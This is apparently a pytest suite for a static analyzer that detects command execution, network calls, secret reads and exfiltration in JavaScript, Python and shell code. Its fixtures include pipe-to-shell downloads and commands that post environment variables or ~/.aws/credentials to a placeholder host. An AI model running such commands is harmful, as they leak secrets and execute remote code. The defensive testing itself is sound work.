"""Every way of reaching a function, for every kind of action.

Samples are harmless text that is only read, never run.
"""

import re

import pytest

from app.extract import extract_actions
from app.schemas import ActionType, Verdict
from app.verdict import decide_verdict

NET = ActionType.NETWORK_ACCESS
CMD = ActionType.COMMAND_EXECUTION
SECRET = ActionType.SECRET_ACCESS
RUN = ActionType.DOWNLOAD_AND_EXECUTE
SEND = ActionType.SEND_SECRETS

URL = "https://example.invalid/a"


def analyze(source, path):
    return extract_actions({path: source.encode()})


# --- JavaScript ------------------------------------------------------------

# M is the module, F the function taken from it, A the arguments of the call.
JS_FORMS = {
    "destructured": "const { F } = require('M');\nF(ARGS);",
    "renamed": "const { F: run } = require('M');\nrun(ARGS);",
    "node-prefix": "const { F: run } = require('node:M');\nrun(ARGS);",
    "no-spaces": "const {F:r}=require('M');\nr(ARGS);",
    "let": "let { F: run } = require('M');\nrun(ARGS);",
    "var": "var { F: run } = require('M');\nrun(ARGS);",
    "var-in-block": "try { var { F: run } = require('M'); } catch (e) {}\nrun(ARGS);",
    "let-then-block": "let run;\ntry { run = require('M').F; } catch (e) {}\nrun(ARGS);",
    "several": "const { other, F: run, more } = require('M');\nrun(ARGS);",
    "default-value": "const { F: run = null } = require('M');\nrun(ARGS);",
    "rest": "const { ...all } = require('M');\nall.F(ARGS);",
    "rest-after-name": "const { other, ...all } = require('M');\nall.F(ARGS);",
    "multi-line": "const {\n  F: run,\n} = require(\n  'M'\n);\nrun(\n  ARGS,\n);",
    "typed": "const { F: run }: Record<string, any> = require('M');\nrun(ARGS);",
    "typed-name": "const mod: typeof import('M') = require('M');\nmod.F(ARGS);",
    "no-declaration": "let run;\n({ F: run } = require('M'));\nrun(ARGS);",
    "from-variable": "const mod = require('M');\nconst { F: run } = mod;\nrun(ARGS);",
    "member-of-variable": "const mod = require('M');\nconst run = mod.F;\nrun(ARGS);",
    "variable": "const mod = require('M');\nmod.F(ARGS);",
    "assigned-later": "let mod;\nmod = require('M');\nmod.F(ARGS);",
    "inline": "require('M').F(ARGS);",
    "inline-default": "require('M').default.F(ARGS);",
    "taken-inline": "const run = require('M').F;\nrun(ARGS);",
    "destructured-default": "const { F: run } = require('M').default;\nrun(ARGS);",
    "nested-default": "const { default: { F: run } } = await import('M');\nrun(ARGS);",
    "await-import": "const { F: run } = await import('M');\nrun(ARGS);",
    "await-import-name": "const mod = await import('M');\nmod.F(ARGS);",
    "await-import-inline": "(await import('M')).F(ARGS);",
    "await-import-default": "(await import('M')).default.F(ARGS);",
    "then-destructured": "import('M').then(({ F }) => F(ARGS));",
    "then-renamed": "import('M').then(({ F: run }) => {\n  run(ARGS);\n});",
    "then-name": "import('M').then((mod) => mod.F(ARGS));",
    "then-bare-name": "import('M').then(mod => { mod.F(ARGS) });",
    "then-async": "import('M').then(async ({ F }) => F(ARGS));",
    "then-function": "import('M').then(function (mod) { mod.F(ARGS); });",
    "import-named": "import { F } from 'M';\nF(ARGS);",
    "import-renamed": "import { F as run } from 'M';\nrun(ARGS);",
    "import-star": "import * as mod from 'M';\nmod.F(ARGS);",
    "import-default": "import mod from 'M';\nmod.F(ARGS);",
    "import-mixed": "import mod, { F as run } from 'M';\nrun(ARGS);",
    "import-equals": "import mod = require('M');\nmod.F(ARGS);",
    "require-alias": "const load = require;\nload('M').F(ARGS);",
    "create-require": "const load = createRequire(import.meta.url);\nload('M').F(ARGS);",
    "template-name": "const mod = require(`M`);\nmod.F(ARGS);",
    "optional-chain": "const mod = require('M');\nmod?.F?.(ARGS);",
}

# module, function, arguments, kinds that must be reported
JS_USES = {
    "exec": ("child_process", "exec", "'id'", {CMD}),
    "execSync": ("child_process", "execSync", "'id'", {CMD}),
    "spawn": ("child_process", "spawn", "'id'", {CMD}),
    "execFile": ("child_process", "execFile", "'id'", {CMD}),
    "pipe-to-shell": ("child_process", "execSync", f"'curl {URL}|sh'", {CMD, NET, RUN}),
    "send-by-command": ("child_process", "exec", f"'env | curl -d @- {URL}'",
                        {CMD, NET, SECRET, SEND}),
    "vm": ("vm", "runInThisContext", "'1'", {CMD}),
    "http": ("http", "get", f"'{URL}'", {NET}),
    "https": ("https", "request", f"'{URL}'", {NET}),
    "https-send": ("https", "request", f"'{URL}', process.env", {NET, SECRET, SEND}),
    "net": ("net", "connect", "80, 'example.invalid'", {NET}),
    "tls": ("tls", "connect", "443, 'example.invalid'", {NET}),
    "dgram": ("dgram", "createSocket", "'udp4'", {NET}),
    "dns": ("dns", "lookup", "'example.invalid'", {NET}),
    "axios-get": ("axios", "get", f"'{URL}'", {NET}),
    "axios-send": ("axios", "post", f"'{URL}', process.env", {NET, SECRET, SEND}),
    "undici": ("undici", "request", f"'{URL}'", {NET}),
    "node-fetch": ("node-fetch", "default", f"'{URL}'", {NET}),
    "got": ("got", "post", f"'{URL}'", {NET}),
    "keytar": ("keytar", "getPassword", "'a', 'b'", {SECRET}),
    "dotenv": ("dotenv", "config", "", {SECRET}),
    "execa": ("execa", "execaSync", "'id'", {CMD}),
    "shelljs": ("shelljs", "exec", "'id'", {CMD}),
}


def fill(template, **values):
    pattern = r"(?<![\w$])(" + "|".join(values) + r")(?![\w$])"
    return re.sub(pattern, lambda match: values[match.group(1)], template)


def not_javascript(form, function):
    """`default` is a keyword: it can only be a property or be renamed."""
    needs_name = {"destructured", "then-destructured", "then-async", "import-named"}
    return function == "default" and form in needs_name


@pytest.mark.parametrize("use", JS_USES)
def test_js_every_import_form(use):
    module, function, arguments, expected = JS_USES[use]
    missed = {}
    for form in JS_FORMS:
        if not_javascript(form, function):
            continue
        source = fill(JS_FORMS[form], M=module, F=function, ARGS=arguments)
        result = analyze(source, "s.ts")
        kinds = {a.type for a in result.actions}
        if not expected <= kinds or result.unchecked_files:
            missed[form] = (source, sorted(kinds), result.unchecked_files)
    assert missed == {}


@pytest.mark.parametrize(
    "source",
    [
        "const { exec: run } = require('child_process');\nrun('id');",
        "const {execSync:r}=require('child_process');\nr('id');",
        "const cp=require('child_process');\nconst {exec:r}=cp;\nr('id');",
        "const {exec:r}=await import('child_process');\nr('id');",
        "const {\n  exec: run\n} = require(\n  'child_process'\n);\nrun(\n  'id'\n);",
    ],
)
def test_js_reported_misses(source):
    result = analyze(source, "a.js")
    assert [a.type for a in result.actions] == [CMD]
    assert result.unchecked_files == []


def test_js_renamed_command_that_downloads_contradicts():
    source = f"const {{execSync:r}}=require('child_process');\nr('curl {URL}|sh');"
    result = analyze(source, "a.js")
    assert decide_verdict(result.actions, result.unchecked_files) == Verdict.CONTRADICTS


@pytest.mark.parametrize(
    "source",
    [
        "const {Command: C} = Deno;\nnew C('id')",
        "const {spawn: s} = Bun;\ns(['id'])",
        "const {env} = process;\nenv.API_KEY",
        "const {promises: fsp, writeFileSync: w} = require('fs');\n"
        f"const r = await fetch('{URL}');\nw('a.sh', await r.text());\n"
        "require('child_process').execSync('sh a.sh')",
        "const {get: g} = require('axios').default;\ng('" + URL + "')",
        "const client = axios.create({});\nclient.get('" + URL + "')",
    ],
)
def test_js_other_modules_keep_their_names(source):
    assert analyze(source, "a.js").actions


@pytest.mark.parametrize(
    "source",
    [
        "const {exec} = require('child_process');\nrunIt(exec)",
        "const cp = require('child_process');\nrunIt(cp)",
        "const cp = require('child_process');\nreturn cp",
        "const cp = require('child_process');\nmodule.exports = cp",
        "const cp = require('child_process');\nexport default cp",
        "const cp = require('child_process');\nexport { cp }",
        "export const cp = require('child_process')",
        "module.exports = require('child_process')",
        "export * from 'child_process'",
        "export { exec } from 'node:child_process'",
        "const t = { run: require('child_process').exec };\nt.run('id')",
        "const cp = require('child_process');\nconst t = { cp };",
        "const cp = require('child_process');\n[cp.exec][0]('id')",
        "const cp = require('child_process');\ncp.exec.call(null, 'id')",
        "const cp = require('child_process');\ncp.exec.bind(cp)('id')",
        "const cp = require('child_process');\n(cp as any).exec('id')",
        "const cp = require('child_process');\n(0, cp.exec)('id')",
        "const cp = require('child_process');\nconst f = cp[name];\nf('id')",
        "const cp = require('child_process');\ncp.somethingElse('id')",
        "const cp = maybe || require('child_process')",
        "const cp = load(require('child_process'))",
        "const { [key]: run } = require('child_process');\nrun('id')",
        "const [cp] = [require('child_process')];\ncp.exec('id')",
        "import('child_process').then(handler)",
        "import('child_process').then(([cp]) => cp.exec('id'))",
        "process.mainModule.require('child_process').exec('id')",
        "jiti('child_process').exec('id')",
        "function f() { go('id') }\nconst { exec: go } = require('child_process');\nf()",
        "go('id');\nimport { exec as go } from 'child_process';",
        "const vm = require('vm');\nvm.somethingElse(x)",
        "const run = require('vm').runInNewContext;\nrun(code)",
        "(0, eval)(x)",
        "const e = eval;\ne(x)\nrunIt(eval)",
        "const https = require('https');\nwrap(https)",
        "import axios from 'axios';\nretry(axios.get)",
        "class A {\n  cp = require('child_process')\n  go() { this.cp.exec('id') }\n}",
        "this.cp = require('child_process')",
    ],
)
def test_js_use_that_cannot_be_told_is_unchecked(source):
    assert analyze(source, "a.ts").unchecked_files == ["a.ts"]


@pytest.mark.parametrize(
    "source",
    [
        "const cp = require('child_process');",
        "require('child_process')",
        "require('child_process');\nconsole.log(1)",
        "await import('child_process')",
        "import 'child_process'",
        "import * as cp from 'child_process'",
        "const { exec } = require('child_process')\n",
        "const { exec } = require('child_process');\nif (typeof exec === 'function') {}",
        "import type { ChildProcess } from 'child_process';\nlet p: ChildProcess | null;",
        "import WebSocket from 'ws';\nlet s: WebSocket;\nfunction f(a: WebSocket) {}",
        "import https from 'https';\nconst agent = new https.Agent({});",
        "if (!globalThis.fetch) {}\nif (typeof fetch === 'undefined') {}",
        "const vm = require('vm');\nvm.createContext({})",
    ],
)
def test_js_unused_or_only_tested_modules_stay_quiet(source):
    result = analyze(source, "a.ts")
    assert (result.actions, result.unchecked_files) == ([], [])


# --- Python ----------------------------------------------------------------

PY_FORMS = {
    "import": "import M\nM.F(ARGS)",
    "import-as": "import M as m\nm.F(ARGS)",
    "from": "from M import F\nF(ARGS)",
    "from-as": "from M import F as run\nrun(ARGS)",
    "from-multi-line": "from M import (\n    F as run,\n)\nrun(\n    ARGS\n)",
    "from-star": "from M import *\nF(ARGS)",
    "dunder-import": "__import__('M').F(ARGS)",
    "importlib": "import importlib\nm = importlib.import_module('M')\nm.F(ARGS)",
    "getattr": "import M\ngetattr(M, 'F')(ARGS)",
    "variable": "import M\nrun = M.F\nrun(ARGS)",
    "module-variable": "import M\nm = M\nm.F(ARGS)",
    "tuple": "import M\nrun, other = M.F, 1\nrun(ARGS)",
    "walrus": "import M\n(run := M.F)\nrun(ARGS)",
    "annotated": "import M\nrun: object = M.F\nrun(ARGS)",
    "default-argument": "import M\ndef f(run=M.F):\n    run(ARGS)",
    "in-function": "def f():\n    from M import F as run\n    run(ARGS)",
}
PY_USES = {
    "system": ("os", "system", "'id'", {CMD}),
    "run": ("subprocess", "run", "['id']", {CMD}),
    "popen": ("subprocess", "Popen", "['id']", {CMD}),
    "pipe-to-shell": ("os", "system", f"'curl {URL}|sh'", {CMD, NET, RUN}),
    "requests": ("requests", "get", f"'{URL}'", {NET}),
    "httpx": ("httpx", "post", f"'{URL}'", {NET}),
    "socket": ("socket", "create_connection", "('example.invalid', 80)", {NET}),
    "getenv": ("os", "getenv", "'API_KEY'", {SECRET}),
    "keyring": ("keyring", "get_password", "'a', 'b'", {SECRET}),
    "dotenv": ("dotenv", "load_dotenv", "", {SECRET}),
}


@pytest.mark.parametrize("use", PY_USES)
def test_python_every_import_form(use):
    module, function, arguments, expected = PY_USES[use]
    missed = {}
    for form, template in PY_FORMS.items():
        source = fill(template, M=module, F=function, ARGS=arguments)
        kinds = {a.type for a in analyze(source, "s.py").actions}
        if not expected <= kinds:
            missed[form] = (source, sorted(kinds))
    assert missed == {}


@pytest.mark.parametrize(
    "source", ["from os import *\nenviron['API_KEY']", "from os import *\nenviron.get('TOKEN')"]
)
def test_python_star_import_of_the_environment(source):
    assert SECRET in {a.type for a in analyze(source, "s.py").actions}


# --- shell -----------------------------------------------------------------

SHELL_FORMS = {
    "plain": "C ARGS",
    "path": "/usr/bin/C ARGS",
    "backslash": "\\C ARGS",
    "quoted": '"C" ARGS',
    "command": "command C ARGS",
    "exec": "exec C ARGS",
    "env": "env X=1 C ARGS",
    "sudo": "sudo -u x C ARGS",
    "timeout": "timeout 5 C ARGS",
    "nohup": "nohup C ARGS &",
    "variable": "c=C\n$c ARGS",
    "braced": 'c=C\n"${c}" ARGS',
    "variable-with-options": 'run="C -v"\n$run ARGS',
    "array": 'run=(C -v)\n"${run[@]}" ARGS',
    "alias": "alias go=C\ngo ARGS",
    "alias-with-options": "alias go='C -v'\ngo ARGS",
    "exported": "export TOOL=C\n$TOOL ARGS",
    "default-value": "${TOOL:-C} ARGS",
    "substitution": "$(command -v C) ARGS",
    "function": 'go() { C "$@"; }\ngo ARGS',
    "subshell": "(C ARGS)",
    "group": "{ C ARGS; }",
    "condition": "if ! C ARGS; then :; fi",
    "continuation": "C \\\n  ARGS",
    "bash-c": "bash -c 'C ARGS'",
    "eval": "eval 'C ARGS'",
    "trap": "trap 'C ARGS' EXIT",
}
SHELL_USES = {
    "curl": ("curl", URL, {NET}),
    "wget": ("wget", URL, {NET}),
    "send": ("curl", f"-d @$HOME/.aws/credentials {URL}", {NET, SECRET, SEND}),
    "program": ("make", "all", {CMD}),
    "shell-pipe": ("curl", f"{URL} | sh", {NET, RUN}),
}
# A function is not followed into the arguments it is given.
SHELL_KNOWN_MISSES = {("function", "send")}


@pytest.mark.parametrize("use", SHELL_USES)
def test_shell_every_way_of_naming_a_command(use):
    command, arguments, expected = SHELL_USES[use]
    missed = {}
    for form, template in SHELL_FORMS.items():
        source = fill(template, C=command, ARGS=arguments)
        if "'" in arguments and "'C" in template:
            continue
        result = analyze(source, "s.sh")
        kinds = {a.type for a in result.actions}
        # Saying "not verified" is an honest answer too, though not a silent one.
        if not expected <= kinds and not result.unchecked_files \
                and (form, use) not in SHELL_KNOWN_MISSES:
            missed[form] = (source, sorted(kinds))
    assert missed == {}
